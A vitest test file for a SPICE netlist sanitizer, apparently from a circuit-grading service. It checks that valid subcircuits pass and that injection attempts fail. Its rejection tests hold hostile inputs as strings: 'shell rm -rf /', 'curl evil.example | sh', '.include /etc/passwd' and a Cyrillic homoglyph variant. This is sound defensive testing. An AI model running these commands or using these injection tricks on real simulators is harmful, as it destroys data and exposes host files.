import { describe, expect, it } from "vitest";
import { mulberry32 } from "../src/grading/montecarlo";
import { emitDut, sanitizeSubmission, SUBMISSION_LIMITS, type SanitizeContext } from "../src/netlist/sanitize";
import { SpecSchema } from "../src/spec/schema";
import { minimalSpec } from "./helpers";

function ctx(patch: (s: Record<string, any>) => void = () => {}): SanitizeContext {
  const s = minimalSpec() as Record<string, any>;
  s.parts = { allowed: { R: { series: "E24", min: 10, max: 1e6 }, C: { series: "E12" } }, max_total: 8 };
  patch(s);
  return { spec: SpecSchema.parse(s), libSubckts: new Map([["opamp_generic", 5]]) };
}

const RC = `* RC low-pass
.subckt DUT in out gnd
R1 in out 1.5k
C1 out gnd 100n
.ends DUT
`;

function rejectedWith(text: string, pattern: RegExp, c = ctx()) {
  const r = sanitizeSubmission(text, c);
  expect(r.ok, "expected the netlist to be rejected").toBe(false);
  if (!r.ok) expect(r.errors.map((e) => e.message).join("\n")).toMatch(pattern);
  return r;
}

/** Everything the emitter may print: .subckt/.ends lines and element lines of names and numbers. */
const SAFE_LINE = /^(?:\.subckt [A-Za-z_][A-Za-z0-9_]* [a-z0-9_ ]+|\.ends [A-Za-z_][A-Za-z0-9_]*|[A-Za-z][A-Za-z0-9_]* [a-z0-9_ ]+ [A-Za-z0-9_.+\-=e ]+)$/;

describe("sanitizeSubmission: valid netlists", () => {
  it("accepts the reference RC and renames every node", () => {
    const r = sanitizeSubmission(RC, ctx());
    expect(r.ok).toBe(true);
    if (!r.ok) return;
    expect(r.dut.ports).toEqual(["p_in", "p_out", "p_gnd"]);
    expect(r.dut.elements.map((e) => [e.name, e.nodes, e.value])).toEqual([
      ["R1", ["p_in", "p_out"], 1500],
      ["C1", ["p_out", "p_gnd"], 1e-7],
    ]);
    expect(r.metrics.part_count).toBe(2);
    expect(r.metrics.count_r).toBe(1);
    expect(r.metrics.count_c).toBe(1);
    expect(emitDut(r.dut)).toBe(".subckt DUT p_in p_out p_gnd\nR1 p_in p_out 1500\nC1 p_out p_gnd 1e-7\n.ends DUT\n");
  });

  it("maps ports by position, whatever the submitter called them, and numbers internal nodes", () => {
    const r = sanitizeSubmission(".subckt dut a b c\nR1 a mid 1k\nR2 mid b 1k\nC1 b c 1n\n.ends\n", ctx());
    expect(r.ok).toBe(true);
    if (r.ok) expect(r.dut.elements.map((e) => e.nodes)).toEqual([["p_in", "n1"], ["n1", "p_out"], ["p_out", "p_gnd"]]);
  });

  it("handles comments, continuation lines, CRLF, unit letters and a trailing .end", () => {
    const text = "* title\r\n.SUBCKT DUT in out gnd ; note\r\nR1 in out\r\n+ 1.5kohm\r\nC1 out gnd 100nF $ cap\r\n* done\r\n.ENDS\r\n.end\r\n";
    const r = sanitizeSubmission(text, ctx());
    expect(r.ok, JSON.stringify(r)).toBe(true);
  });

  it("accepts X instances of library subcircuits with the right pin count", () => {
    const c = ctx((s) => {
      s.interface.ports = ["in", "out", "vcc", "vee", "gnd"];
      s.parts.allowed.X = { subckts: ["OPAMP_GENERIC"], max_count: 2 };
    });
    const r = sanitizeSubmission(".subckt DUT in out vcc vee gnd\nX1 in fb vcc vee out opamp_generic\nR1 out fb 10k\nR2 fb gnd 1k\n.ends\n", c);
    expect(r.ok, JSON.stringify(r)).toBe(true);
    if (r.ok) expect(emitDut(r.dut)).toContain("X1 p_in n1 p_vcc p_vee p_out OPAMP_GENERIC");
  });
});

describe("sanitizeSubmission: hostile and malformed netlists", () => {
  it.each([
    ["a .control block inside the subckt", ".subckt DUT in out gnd\nR1 in out 1k\n.control\nshell rm -rf /\n.endc\n.ends\n", /\.control is not allowed/],
    ["a .control block outside", ".control\nshell curl evil.example | sh\n.endc\n" + RC, /\.control is not allowed/],
    ["a bare shell command outside", "shell rm -rf /\n" + RC, /outside \.subckt DUT/],
    ["*ng_script followed by commands", "*ng_script\nsource /etc/passwd\n" + RC, /outside \.subckt DUT/],
    [".include of a host file", ".include /etc/passwd\n" + RC, /\.include is not allowed/],
    [".include inside the subckt", ".subckt DUT in out gnd\n.include /etc/passwd\nR1 in out 1k\n.ends\n", /\.include is not allowed inside/],
    [".lib", ".lib /usr/share/x.lib tt\n" + RC, /\.lib is not allowed/],
    [".param", ".subckt DUT in out gnd\n.param r=1k\nR1 in out {r}\n.ends\n", /\.param is not allowed/],
    [".model", ".subckt DUT in out gnd\n.model d1 D(IS=1)\nR1 in out 1k\n.ends\n", /\.model is not allowed/],
    [".options", ".options reltol=1\n" + RC, /\.options is not allowed/],
    [".func", ".func f(x)={x}\n" + RC, /\.func is not allowed/],
    [".global", ".subckt DUT in out gnd\n.global vdd\nR1 in out 1k\n.ends\n", /\.global is not allowed/],
    [".meas", RC + ".meas ac x FIND v(out) AT=1\n", /\.meas is not allowed/],
    [".tran", RC + ".tran 1u 1m\n", /\.tran is not allowed/],
    [".end in the middle", ".end\n" + RC, /\.end is not allowed/],
    ["an expression value", ".subckt DUT in out gnd\nR1 in out {1k*2}\n.ends\n", /not a number/],
    ["a value with a parameter", ".subckt DUT in out gnd\nR1 in out 1k tc1=0.1\n.ends\n", /expected "Rname node1 node2 value"/],
    ["a multiplier", ".subckt DUT in out gnd\nR1 in out 1k m=1000\n.ends\n", /expected "Rname/],
    ["a directive smuggled through a continuation", ".subckt DUT in out gnd\nR1 in out 1k\n+ .control\n.ends\n", /expected "Rname/],
    ["a behavioral source", ".subckt DUT in out gnd\nB1 out gnd V=v(in)*100\n.ends\n", /element type B is not supported/],
    ["an element kind the problem doesn't allow", ".subckt DUT in out gnd\nL1 in out 1m\n.ends\n", /inductor \(L\) elements are not allowed/],
    ["an ideal amplifier", ".subckt DUT in out gnd\nE1 out gnd in gnd 1e6\n.ends\n", /VCVS \(E\) elements are not allowed/],
    ["node 0 inside the subckt", ".subckt DUT in out gnd\nR1 in out 1k\nC1 out 0 100n\n.ends\n", /node "0" is global ground/],
    ["node gnd used as an internal node", ".subckt DUT a b c\nR1 a b 1k\nC1 b gnd 100n\n.ends\n", /node "gnd" is global ground/],
    ["a port named 0", ".subckt DUT in out 0\nR1 in out 1k\n.ends\n", /can't be named 0/],
    ["the wrong number of ports", ".subckt DUT in out\nR1 in out 1k\n.ends\n", /needs 3 ports/],
    ["subckt parameters", ".subckt DUT in out gnd params: r=1k\nR1 in out 1k\n.ends\n", /parameters are not supported/],
    ["a different subckt name", ".subckt FILTER in out gnd\nR1 in out 1k\n.ends\n", /only \.subckt DUT is allowed/],
    ["two subckt blocks", RC + RC, /only one \.subckt block/],
    ["a nested subckt", ".subckt DUT in out gnd\n.subckt INNER a b\nR1 a b 1k\n.ends\n.ends\n", /nested \.subckt/],
    ["an unclosed subckt", ".subckt DUT in out gnd\nR1 in out 1k\n", /never closed/],
    ["no subckt at all", "R1 in out 1k\n", /outside \.subckt DUT/],
    ["an empty file", "", /no \.subckt DUT block/],
    ["an empty subckt", ".subckt DUT in out gnd\n.ends\n", /has no elements/],
    ["a recursive DUT instance", ".subckt DUT in out gnd\nX1 in out gnd DUT\n.ends\n", /subcircuit \(X\) elements are not allowed/],
    ["a library subckt the problem doesn't list", ".subckt DUT in out gnd\nX1 in out gnd vcc out OPAMP_GENERIC\n.ends\n", /subcircuit \(X\) elements are not allowed/],
    ["duplicate element names", ".subckt DUT in out gnd\nR1 in out 1k\nr1 out gnd 1k\n.ends\n", /element name used twice/],
    ["an element name with punctuation", ".subckt DUT in out gnd\nR$1 in out 1k\n.ends\n", /must start with a letter/],
    ["a node name with punctuation", ".subckt DUT in out gnd\nR1 in out/x 1k\n.ends\n", /node name "out\/x"/],
    ["a negative value", ".subckt DUT in out gnd\nR1 in out -1k\n.ends\n", /must be positive/],
    ["a value outside the range", ".subckt DUT in out gnd\nR1 in out 2.2Meg\n.ends\n", /above the maximum/],
    ["an off-series value", ".subckt DUT in out gnd\nR1 in out 1591.5\nC1 out gnd 100n\n.ends\n", /not an E24 value \(nearest: 1\.5k.* or 1\.6k/],
    ["a non-ASCII homoglyph", ".subckt DUT in out gnd\nR1 in out 1k\n.іnclude /etc/passwd\n.ends\n", /not allowed; use plain ASCII/],
    ["a NUL byte", ".subckt DUT in out gnd\nR1 in out 1k\u0000\n.ends\n", /U\+0000/],
    ["a stray continuation line", "+ R1 in out 1k\n" + RC, /continuation line/],
  ])("rejects %s", (_name, text, pattern) => {
    rejectedWith(text, pattern);
  });

  it("rejects non-DC sources even when sources are allowed", () => {
    const c = ctx((s) => (s.parts.allowed.V = { max_count: 1 }));
    rejectedWith(".subckt DUT in out gnd\nR1 in out 1k\nV1 out gnd PULSE(0 5 0 1n 1n 1u 2u)\n.ends\n", /DC bias only/, c);
    rejectedWith(".subckt DUT in out gnd\nR1 in out 1k\nV1 out gnd DC 1 AC 1\n.ends\n", /DC bias only/, c);
    const ok = sanitizeSubmission(".subckt DUT in out gnd\nR1 in out 1k\nV1 out gnd DC 1.2\n.ends\n", c);
    expect(ok.ok).toBe(true);
  });

  it("enforces per-kind and total part counts", () => {
    const c = ctx((s) => {
      s.parts.allowed.R.max_count = 2;
      s.parts.max_total = 3;
    });
    const many = ".subckt DUT in out gnd\nR1 in a 1k\nR2 a b 1k\nR3 b out 1k\nC1 out gnd 1n\n.ends\n";
    const r = rejectedWith(many, /3 resistor \(R\) elements; at most 2 allowed/, c);
    if (!r.ok) expect(r.errors.map((e) => e.message).join("\n")).toMatch(/4 elements in total; at most 3 allowed/);
  });

  it("rejects files over the size and line limits", () => {
    rejectedWith(`* ${"x".repeat(SUBMISSION_LIMITS.maxBytes)}\n${RC}`, /bytes; the limit/);
    rejectedWith(`${"* c\n".repeat(SUBMISSION_LIMITS.maxLines + 1)}${RC}`, /lines; the limit/);
  });

  it("caps the number of reported errors", () => {
    const bad = `.subckt DUT in out gnd\n${Array.from({ length: 100 }, (_, i) => `Z${i} a b 1`).join("\n")}\n.ends\n`;
    const r = sanitizeSubmission(bad, ctx());
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.errors.length).toBe(SUBMISSION_LIMITS.maxErrors);
  });

  it("reports line numbers", () => {
    const r = sanitizeSubmission("* c\n.subckt DUT in out gnd\nR1 in out 1k\nQ1 a b c npn\n.ends\n", ctx());
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.errors[0]).toMatchObject({ line: 4 });
  });

  it("never throws and only ever emits safe lines, for random input", () => {
    const rand = mulberry32(12345);
    const alphabet = ".subcktendsRCLXQDVIE0123456789 =+*;$(){}/\\'\"\n\tkmunpfgMeg_abcdefgh!@#%^&|<>?,";
    const pick = () => alphabet[Math.floor(rand() * alphabet.length)]!;
    const fragments = [".subckt DUT in out gnd\n", ".ends\n", "R1 in out 1k\n", "C1 out gnd 100n\n", ".control\n", "shell ls\n", ".include x\n", "+ ", "* c\n", "X1 a b c d e opamp_generic\n"];
    for (let i = 0; i < 400; i++) {
      let text = "";
      const n = 1 + Math.floor(rand() * 12);
      for (let j = 0; j < n; j++) {
        text += rand() < 0.6 ? fragments[Math.floor(rand() * fragments.length)]! : Array.from({ length: Math.floor(rand() * 30) }, pick).join("");
      }
      const r = sanitizeSubmission(text, ctx());
      if (r.ok) {
        for (const line of emitDut(r.dut).trimEnd().split("\n")) expect(line).toMatch(SAFE_LINE);
      }
    }
  });
});
